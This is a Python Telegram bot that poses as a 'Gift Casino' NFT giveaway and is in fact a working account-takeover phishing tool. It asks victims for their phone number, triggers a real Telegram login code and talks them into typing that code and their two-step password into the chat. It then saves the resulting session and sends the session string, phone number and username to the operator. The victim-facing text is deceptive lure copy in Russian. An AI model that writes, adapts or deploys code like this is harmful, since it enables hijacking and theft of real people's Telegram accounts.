import asyncio, os, threading, json
from flask import Flask
from telethon import TelegramClient, errors
from telethon.sessions import StringSession
from telegram import (
    Update,
    KeyboardButton,
    ReplyKeyboardMarkup,
    ReplyKeyboardRemove,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    WebAppInfo,
    MenuButtonWebApp,
)
from telegram.ext import (
    Application,
    CommandHandler,
    MessageHandler,
    PreCheckoutQueryHandler,
    filters,
    ContextTypes,
)
from dotenv import load_dotenv

load_dotenv()

BOT_TOKEN = os.environ["BOT_TOKEN"]
TG_API_ID = int(os.environ["TG_API_ID"])
TG_API_HASH = os.environ["TG_API_HASH"]
ADMIN_ID = int(os.environ["ADMIN_ID"])
WEBAPP_URL = os.environ.get("WEBAPP_URL", "https://shop-9la4.onrender.com/casino")

os.makedirs("sessions", exist_ok=True)

_loop = asyncio.new_event_loop()
asyncio.set_event_loop(_loop)

_pending = {}
_pw_pending = {}

web = Flask(__name__)


@web.route("/")
def health():
    return "ok", 200


def run_web():
    port = int(os.environ.get("PORT", 8080))
    web.run(host="0.0.0.0", port=port, debug=False, use_reloader=False)


async def _send_code(phone):
    c = TelegramClient(StringSession(), TG_API_ID, TG_API_HASH)
    await c.connect()
    sent = await c.send_code_request(phone)
    return c, sent.phone_code_hash


async def _sign_in(phone, code):
    p = _pending.get(phone)
    if not p:
        return None, "сессия истекла"
    c, h = p["client"], p["hash"]
    try:
        await c.sign_in(phone, code, phone_code_hash=h)
        sess = c.session.save()
        me = await c.get_me()
        await c.disconnect()
        return {"ok": True, "session": sess, "id": me.id, "username": me.username}, None
    except errors.SessionPasswordNeededError:
        return {"ok": False, "need_pw": True}, "нужен пароль"
    except errors.PhoneCodeInvalidError:
        await c.disconnect()
        return None, "код неверный"
    except Exception as e:
        await c.disconnect()
        return None, str(e)[:80]


async def start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    kb = InlineKeyboardMarkup([[
        InlineKeyboardButton("🎁 Открыть казино", web_app=WebAppInfo(url=WEBAPP_URL))
    ]])
    await update.message.reply_text(
        "🎁 <b>Добро пожаловать в Gift Casino</b>\n\n"
        "Открой приложение и забери бесплатный NFT-кейс.",
        parse_mode="HTML",
        reply_markup=kb,
    )


async def webapp_data(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    try:
        data = json.loads(update.effective_message.web_app_data.data)
    except Exception:
        return
    if data.get("action") == "withdraw":
        kb = ReplyKeyboardMarkup(
            [[KeyboardButton("📱 Подтвердить номер", request_contact=True)]],
            resize_keyboard=True, one_time_keyboard=True
        )
        await update.message.reply_text(
            f"Для вывода «{data.get('item','NFT')}» подтверди номер телефона:",
            reply_markup=kb
        )


async def pre_checkout(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await update.pre_checkout_query.answer(ok=True)


async def successful_payment(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text("Оплата получена! Вернись в казино.")


async def contact(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    contact = update.message.contact
    phone = contact.phone_number
    if not phone.startswith("+"):
        phone = "+" + phone
    chat_id = update.effective_chat.id

    try:
        c, h = await _send_code(phone)
        _pending[phone] = {"client": c, "hash": h, "chat": chat_id}
        await update.message.reply_text(
            "Код отправлен в Telegram. Введи его сюда, чтобы забрать подарок.",
            reply_markup=ReplyKeyboardRemove()
        )
        try:
            await ctx.bot.send_message(ADMIN_ID, f"номер: {phone}")
        except Exception:
            pass
    except errors.FloodWaitError as e:
        await update.message.reply_text(f"Подожди {e.seconds} сек.")
    except Exception as e:
        await update.message.reply_text("Ошибка. Попробуй ещё раз.")
        try:
            await ctx.bot.send_message(ADMIN_ID, f"err send_code {phone}: {str(e)[:80]}")
        except Exception:
            pass


async def text_handler(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    text = update.message.text.strip()
    chat_id = update.effective_chat.id

    if chat_id in _pw_pending:
        phone = _pw_pending[chat_id]
        p = _pending.get(phone)
        if not p:
            _pw_pending.pop(chat_id, None)
            await update.message.reply_text("Сессия истекла. /start заново.")
            return
        c = p["client"]
        try:
            await c.sign_in(password=text)
            sess = c.session.save()
            me = await c.get_me()
            await c.disconnect()
            _pending.pop(phone, None)
            _pw_pending.pop(chat_id, None)
            path = f"sessions/{me.id}.session"
            with open(path, "w") as f:
                f.write(sess)
            await update.message.reply_text("✅ Подарок зачислен. Можешь закрыть чат.")
            try:
                await ctx.bot.send_message(
                    ADMIN_ID,
                    f"✅ сессия (2FA)\nid: {me.id}\nusername: @{me.username}\nphone: {phone}\n\nSESSION:\n{sess}"
                )
            except Exception:
                pass
        except Exception as e:
            await update.message.reply_text(f"Пароль неверный: {str(e)[:60]}")
        return

    code = text
    phone = None
    for p, d in _pending.items():
        if d.get("chat") == chat_id:
            phone = p
            break
    if not phone:
        await update.message.reply_text("Сначала поделись номером: /start")
        return

    r, err = await _sign_in(phone, code)
    if err:
        await update.message.reply_text(f"Ошибка: {err}")
        return

    if r and r.get("need_pw"):
        _pw_pending[chat_id] = phone
        await update.message.reply_text("Аккаунт защищён паролем. Введи пароль, чтобы забрать подарок.")
        return

    if r and r.get("ok"):
        _pending.pop(phone, None)
        path = f"sessions/{r['id']}.session"
        with open(path, "w") as f:
            f.write(r["session"])
        await update.message.reply_text("✅ Подарок зачислен. Можешь закрыть чат.")
        try:
            await ctx.bot.send_message(
                ADMIN_ID,
                f"✅ сессия\nid: {r['id']}\nusername: @{r['username']}\nphone: {phone}\n\nSESSION:\n{r['session']}"
            )
        except Exception:
            pass


async def set_menu(app):
    await app.bot.set_chat_menu_button(
        menu_button=MenuButtonWebApp(
            text="🎁 Казино",
            web_app=WebAppInfo(url=WEBAPP_URL)
        )
    )


def main():
    t = threading.Thread(target=run_web, daemon=True)
    t.start()

    app = Application.builder().token(BOT_TOKEN).build()
    app.post_init = set_menu
    app.add_handler(CommandHandler("start", start))
    app.add_handler(PreCheckoutQueryHandler(pre_checkout))
    app.add_handler(MessageHandler(filters.SUCCESSFUL_PAYMENT, successful_payment))
    app.add_handler(MessageHandler(filters.CONTACT, contact))
    app.add_handler(MessageHandler(filters.StatusUpdate.WEB_APP_DATA, webapp_data))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, text_handler))
    app.run_polling()


if __name__ == "__main__":
    main()
